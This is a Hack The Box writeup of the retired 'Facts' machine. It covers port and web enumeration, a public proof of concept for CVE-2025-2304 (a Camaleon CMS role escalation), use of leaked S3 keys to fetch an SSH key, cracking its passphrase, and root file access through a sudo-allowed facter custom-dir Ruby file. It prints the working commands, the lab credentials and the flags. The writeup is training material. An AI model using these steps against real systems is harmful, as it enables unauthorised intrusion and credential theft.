---
title: HTB "Facts" Machine Writeup
author: Chris Barcy
pubDatetime: 2026-12-03T05:17:20Z
featured: true
draft: false
tags:
  - htb
  - pentest
  - cybersecurity
description: A writeup of the "Facts" Machine on Hack the Box.
canonicalURL: https://github.com/chrisbarcy/HTB-Facts-Machine-Writeup/
---

# HTB "Facts" Machine Writeup

## Introduction:
"Facts" is a retired HTB box dealing with a privilege escalation vulnerability in a CMS service, enumeration of an AWS s3 bucket, and privilege escalation due to a misconfigured sudo policy on a specific binary.

## Enumeration:

I started by performing a port scan on the target machine to see what services it has running. `sudo nmap -sS -p- --min-rate 2000 $TARGET` returned the following:

```Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-24 10:38 PDT
Nmap scan report for 10.129.244.96
Host is up (0.090s latency).
Not shown: 65532 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
54321/tcp open  unknown
```
I scanned for version information about the services running on these three ports. Running `sudo nmap -sC -sV -p 22,80,54321 $TARGET`, we get the following output:

```Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-24 10:39 PDT

Nmap scan report for 10.129.244.96
Host is up (0.083s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.9p1 Ubuntu 3ubuntu3.2 (Ubuntu Linux
; protocol 2.0)
| ssh-hostkey:
|   256 4d:d7:b2:8c:d4:df:57:9c:a4:2f:df:c6:e3:01:29:89 (ECDSA)
|_  256 a3:ad:6b:2f:4a:bf:6f:48:ac:81:b9:45:3f:de:fb:87 (ED25519)
80/tcp    open  http    nginx 1.26.3 (Ubuntu)
|_http-title: Did not follow redirect to http://facts.htb/
|_http-server-header: nginx/1.26.3 (Ubuntu)
54321/tcp open  http    Golang net/http server
|_http-title: Did not follow redirect to http://10.129.244.96:9001
|_http-server-header: MinIO
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.0 400 Bad Request
|     Accept-Ranges: bytes
|     Content-Length: 303
|     Content-Type: application/xml
|     Server: MinIO
|     Strict-Transport-Security: max-age=31536000; includeSubDomains
|     Vary: Origin
|     X-Amz-Id-2: dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b
658df7ac2e3e8
|     X-Amz-Request-Id: 18CECE8DD6F5EAEB
|     X-Content-Type-Options: nosniff
|     X-Xss-Protection: 1; mode=block
|     Date: Mon, 24 Aug 2026 17:40:10 GMT
|     <?xml version="1.0" encoding="UTF-8"?>
|     <Error><Code>InvalidRequest</Code><Message>Invalid Request (inv
alid argument)</Message><Resource>/nice ports,/Trinity.txt.bak</Resou
rce><RequestId>18CECE8DD6F5EAEB</RequestId><HostId>dd9025bab4ad464b04
9177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8</HostId></Error>
|   GenericLines, Help, RTSPRequest, SSLSessionReq:
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest:
|     HTTP/1.0 400 Bad Request
|     Accept-Ranges: bytes
|     Content-Length: 276
|     Content-Type: application/xml
|     Server: MinIO
|     Strict-Transport-Security: max-age=31536000; includeSubDomains
|     Vary: Origin
|     X-Amz-Id-2: dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b
658df7ac2e3e8
|     X-Amz-Request-Id: 18CECE8A131E34A2
|     X-Content-Type-Options: nosniff
|     X-Xss-Protection: 1; mode=block
|     Date: Mon, 24 Aug 2026 17:39:54 GMT
|     <?xml version="1.0" encoding="UTF-8"?>
|     <Error><Code>InvalidRequest</Code><Message>Invalid Request (inv
alid argument)</Message><Resource>/</Resource><RequestId>18CECE8A131E
34A2</RequestId><HostId>dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af92
51148b658df7ac2e3e8</HostId></Error>
|   HTTPOptions:
|     HTTP/1.0 200 OK
|     Vary: Origin
|     Date: Mon, 24 Aug 2026 17:39:54 GMT
|_    Content-Length: 0
1 service unrecognized despite returning data. If you know the servic
e/version, please submit the following fingerprint at https://nmap.or
g/cgi-bin/submit.cgi?new-service :
SF-Port54321-TCP:V=7.95%I=7%D=8/24%Time=6A8C81EA%P=x86_64-pc-linux-gn
u%r[cutting out the rest of the output here for brevity]
Nmap done: 1 IP address (1 host up) scanned in 31.90 seconds
```

Although the output is slightly mangled, we see that the machine has three services running: first, OpenSSH 9.9p1 on port 22, second, an nginx 1.26.3 on port 80, and third, MinIO on port 54321. Researching these versions revealed numerous vulnerabilities, but nothing that offered a foothold.

I went to look at the nginx website but was redirected to `http://facts.htb`. After associating the IP with this domain in my host file, the website appeared as follows:

![Homepage](images/homepage.png)

![Comments](images/comments.png)

After poking around, nothing looked like it offered any immediate attack surface. I pivoted to web enumeration by running a gobuster scan `gobuster dir -u http://facts.htb/ -w /usr/share/dirbuster/wordlists/d
irectory-list-2.3-small.txt` and received the following output:

```
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://facts.htb/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/dirbuster/wordlists/directory-list-
2.3-small.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index                (Status: 200) [Size: 11113]
/search               (Status: 200) [Size: 19187]
/rss                  (Status: 200) [Size: 183]
/sitemap              (Status: 200) [Size: 3508]
/en                   (Status: 200) [Size: 11109]
/page                 (Status: 200) [Size: 19593]
/welcome              (Status: 200) [Size: 11966]
/admin                (Status: 302) [Size: 0] [--> http://facts.htb/admin/l
ogin]
/post                 (Status: 200) [Size: 11308]
/ajax                 (Status: 200) [Size: 0]
/Index                (Status: 200) [Size: 11113]
/up                   (Status: 200) [Size: 73]
Progress: 936 / 87665 (1.07%)^C
[!] Keyboard interrupt detected, terminating.
Progress: 942 / 87665 (1.07%)
===============================================================
Finished
===============================================================
```

`/admin` looked like an obvious choice here. Heading to `/admin`, the site displayed the following:

![Admin](images/admin_login.png)

Looking at the source HTML also revealed the following:

`<link rel="stylesheet" href="/assets/camaleon_cms/admin/admin-basic-manifest-4a345527ab92050e4ecb0f7d9d30c6090c451165b9ffaf00266b2aa5231cda7f.css" media="all" />`

Camaleon CMS is referenced here, which appeared to be what the site was running on. Looking up Camaleon CMS vulnerabilities, I found CVE-2025-2304: Authenticated Privilege Escalation (Role Change) + Optional S3 Config Leak.

Seeing this, my plan became the following: **make my own account in the admin panel, log in, and use CVE-2025-2304 to gain escalated privileges, then review the new attack surface I would have as admin.**

## Foothold

I made an account using `testadmin` for both username and password

![MakingAccount](images/making_account.png)

and was able to log in successfuly:

![LogIn](images/we_re_in.png)

After logging in, I found a POC for CVE-2025-2304 at [this](https://github.com/d3vn0mi/cve-2025-2304-poc) repository. After verifying the Python script, I tested it against the target `python3 cve-2025-2304.py http://facts.htb -u testadmin -p testadmin` and received the following output:

```
============================================================
  CVE-2025-2304 - Camaleon CMS Privilege Escalation PoC
  Pre-Registered User Version
============================================================

[*] Target: http://facts.htb
[*] Username: testadmin
[*] Password: *********

[*] Logging in as testadmin...
[+] Successfully logged in

[*] Checking CMS version...
[*] Detected version: 2.9.0
[+] Version is VULNERABLE (< 2.9.1)

============================================================
[*] Testing CVE-2025-2304 Mass Assignment Vulnerability
============================================================

[*] Target User: testadmin (ID: 5)
[*] Current Role: Client (client)
[*] Password will remain unchanged

[1/7] Testing: AJAX endpoint - user[role]
   ✗ Failed
[2/7] Testing: AJAX endpoint - password[role]

============================================================
[+] EXPLOITATION SUCCESSFUL!
============================================================
[+] Privilege Escalation: Client → Administrator
[+] Vulnerable Endpoint: /admin/users/5/updated_ajax
[+] Working Payload: {'password[role]': 'admin'}
[+] Password Unchanged: User can still login normally
[+] CVE-2025-2304 CONFIRMED!

[✓] CVE-2025-2304 VULNERABILITY CONFIRMED
```

After the exploit ran, I was kicked out of the site. Logging back in, I confirmed that I now had Administrator privileges. I noticed also that I now had the option to "impersonate" the real admin account, so I did.

![AdminPrivileges](images/we_re_so_in.png)

Going through the original admin's configuration, I was brought to a page with AWS s3 credentials.

![Config](images/config_page.png)

I used the following commands to set up my own profile in order to view the buckets and what is inside them. I found the `internal` bucket and, inside, ssh keys, which I copied.

```
$ aws configure --profile testprofile

AWS Access Key ID [None]: AKIA742CA4C1645BDB9F
AWS Secret Access Key [None]: DDmplAV1F+QefneERaDW8d0EZFs4b1LnicijQ1t5
Default region name [None]: us-east-1
Default output format [None]:

$ aws --profile testprofile --endpoint-url=http://facts.htb:54321 s3 ls

2025-09-11 05:06:52 internal
2025-09-11 05:06:52 randomfacts

$ aws --profile testprofile --endpoint-url=http://facts.htb:54321 s3 ls internal

                          PRE .bundle/
                          PRE .cache/
                          PRE .ssh/
2026-01-08 10:45:13        220 .bash_logout
2026-01-08 10:45:13       3900 .bashrc
2026-01-08 10:47:17         20 .lesshst
2026-01-08 10:47:17        807 .profile

$ aws --profile testprofile --endpoint-url=http://facts.htb:54321 s3 ls internal/.ssh/

2026-08-24 10:37:32         82 authorized_keys
2026-08-24 10:37:32        464 id_ed25519

$ aws --profile testprofile --endpoint-url=http://facts.htb:54321 s3 cp s3://internal/.ssh/id_ed25519 key

download: s3://internal/.ssh/id_ed25519 to ./key
```

At this point, I used `ssh2john` to get a hash from the ssh key, and then used `john` to crack the hash:

```
$ /usr/share/john/ssh2john.py ./key > hash

$ john hash --wordlist=/usr/share/wordlists/rockyou.txt

Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 2 for all loaded hashes
Cost 2 (iteration count) is 24 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:01:27 0.01% (ETA: 2026-09-02 10:56) 0g/s 22.73p/s 22.73c/s 22.73C/s melinda..je
susfreak
0g 0:00:01:37 0.01% (ETA: 2026-09-02 08:48) 0g/s 23.05p/s 23.05c/s 23.05C/s cedric..spr
ite
0g 0:00:01:59 0.02% (ETA: 2026-09-02 11:14) 0g/s 22.79p/s 22.79c/s 22.79C/s peanuts..bh
abes
0g 0:00:02:00 0.02% (ETA: 2026-09-02 10:33) 0g/s 22.78p/s 22.78c/s 22.78C/s bebito..vic
toria1
0g 0:00:02:02 0.02% (ETA: 2026-09-02 11:30) 0g/s 22.81p/s 22.81c/s 22.81C/s meagan..med
icina
dragonballz      (./key)
1g 0:00:02:18 DONE (2026-08-24 12:50) 0.007242g/s 23.17p/s 23.17c/s 23.17C/s grecia..im
issu
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

After finding that the password is `dragonballz`, I was able to use `ssh-keygen` to find the user it belonged to, and log in:

```
$ ssh-keygen -y -f ./key

Enter passphrase for "./key":
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOqmHmEfA3CJMHSlyc+pz4+Hh1fhJZ79X00dcDhyeg4u trivia
@facts.htb

$ ssh -i ./key trivia@$TARGET

Enter passphrase for key './key':
Last login: Wed May 13 13:08:02 UTC 2026 from 10.10.14.3 on ssh
Welcome to Ubuntu 25.04 (GNU/Linux 6.14.0-37-generic x86_64)

* Documentation:  https://help.ubuntu.com
* Management:     https://landscape.canonical.com
* Support:        https://ubuntu.com/pro

System information as of Mon Aug 24 07:55:07 PM UTC 2026

 System load:           0.32
 Usage of /:            72.4% of 7.28GB
 Memory usage:          18%
 Swap usage:            0%
 Processes:             220
 Users logged in:       1
 IPv4 address for eth0: 10.129.244.96
 IPv6 address for eth0: dead:beef::a0de:adff:fee8:8fe8


1 update can be applied immediately.
To see these additional updates run: apt list --upgradable

The list of available updates is more than a week old.
To check for new updates run: sudo apt update
trivia@facts:~$
```

From here, getting the user flag was trivial:
```
trivia@facts:~$ cd /home
trivia@facts:/home$ ls
trivia  william
trivia@facts:/home$ cd william
trivia@facts:/home/william$ ls
user.txt
trivia@facts:/home/william$ cat user.txt
d5f448bf9f45b7e3ca8ac823bcac8d3c
```

## Privilege Escalation

Checking what apps `trivia` is allowed to run as sudo, we see that `/usr/bin/facter` can be run with sudo privileges without a password. Running the binary as sudo returned the following:

```
trivia@facts:/home/william$ sudo /usr/bin/facter
disks => {
 sda => {
   model => "Virtual disk",
   serial => "6000c29d9baa1a6a7f26c811f7661c76",
   size => "10.00 GiB",
   size_bytes => 10737418240,
   type => "ssd",
   vendor => "VMware",
   wwn => "0x6000c29d9baa1a6a7f26c811f7661c76"
 }
}
dmi => {
 bios => {
   release_date => "11/12/2020",
   vendor => "Phoenix Technologies LTD",
   version => "6.00"
 },
 board => {
   manufacturer => "Intel Corporation",
   product => "440BX Desktop Reference Platform",
   serial_number => "None"
 },
 chassis => {
   asset_tag => "No Asset Tag",
   type => "Other"
 },
 manufacturer => "VMware, Inc.",
 product => {
   name => "VMware Virtual Platform",
   serial_number => "VMware-42 30 4f 62 1d ba 60 6c-94 47 5b 89 5a c5 0d 81",
   uuid => "624f3042-ba1d-6c60-9447-5b895ac50d81",
   version => "None"
 }
}
facterversion => 4.10.0
filesystems => btrfs,ext2,ext3,ext4,squashfs,vfat
fips_enabled => false
hypervisors => {
 vmware => {
 }
}
identity => {
 gid => 0,
 group => "root",
 privileged => true,
 uid => 0,
 user => "root"
}
is_virtual => true
kernel => Linux
kernelmajversion => 6.14
kernelrelease => 6.14.0-37-generic
kernelversion => 6.14.0
...
```

I thought it might be a binary solely for getting system information, but decided to check the flags:

```
trivia@facts:/home/william$ sudo /usr/bin/facter --help
Usage
=====

 facter [options] [query] [query] [...]

Options
=======
          [--color]                      Enable color output.
          [--no-color]                   Disable color output.
       -c [--config]                     The location of the config file.
          [--custom-dir]                 A directory to use for custom facts.
       -d [--debug]                      Enable debug output.
          [--external-dir]               A directory to use for external facts.
          [--hocon]                      Output in Hocon format.
       -j [--json]                       Output in JSON format.
       -l [--log-level]                  Set logging level. Supported levels are: none
, trace, debug, info, warn, error, and fatal.
          [--no-block]                   Disable fact blocking.
          [--no-cache]                   Disable loading and refreshing facts from the
cache
          [--no-custom-facts]            Disable custom facts.
          [--no-external-facts]          Disable external facts.
          [--no-ruby]                    Disable loading Ruby, facts requiring Ruby, a
nd custom facts.
          [--trace]                      Enable backtraces for custom facts.
          [--verbose]                    Enable verbose (info) output.
          [--show-legacy]                Show legacy facts when querying all facts.
       -y [--yaml]                       Output in YAML format.
          [--strict]                     Enable more aggressive error reporting.
       -t [--timing]                     Show how much time it took to resolve each fa
ct
          [--sequential]                 Resolve facts sequentially
          [--http-debug]                 Whether to write HTTP request and responses t
o stderr. This should never be used in production.
       -p [--puppet]                     Load the Puppet libraries, thus allowing Fact
er to load Puppet-specific facts.
       -v [--version]                    Print the version
          [--list-block-groups]          List block groups
          [--list-cache-groups]          List cache groutrps
       -h [--help]                       Help for all arguments
```

From this output, I realized this binary was likely the privilege escalation vector. Looking the binary up on [GTFOBins](https://gtfobins.org/), I found that it executes the first `.rb` file in whatever directory is passed to `--custom-dir` with inherited privileges. I tried first to create a shell in pwd:

```
trivia@facts:/home/william$ echo 'exec("cat /root/root.txt")' > shell.rb
-bash: shell.rb: Permission denied
```
Then tried `/tmp`, which finally produced the root flag.

```
trivia@facts:/home/william$ echo 'exec("cat /root/root.txt")' > /tmp/shell.rb
trivia@facts:/home/william$ sudo facter --custom-dir=/tmp
0af4133702c82653ff658f1df83fcce3
trivia@facts:/home/william$
```
